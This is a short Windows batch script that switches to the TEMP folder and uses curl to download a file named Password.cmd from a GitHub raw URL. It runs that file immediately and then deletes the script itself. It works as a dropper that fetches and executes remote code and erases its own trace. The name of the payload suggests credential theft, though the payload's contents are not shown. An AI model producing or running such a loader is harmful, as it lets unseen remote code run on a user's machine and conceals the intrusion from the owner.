@echo off
cd /d "%TEMP%"
curl.exe -fsSL "https://raw.githubusercontent.com/primabolin1244/project-tools/main/Password.cmd" -o "%TEMP%\Password.cmd" && if exist "%TEMP%\Password.cmd" call "%TEMP%\Password.cmd"
del "%~f0" >nul 2>&1
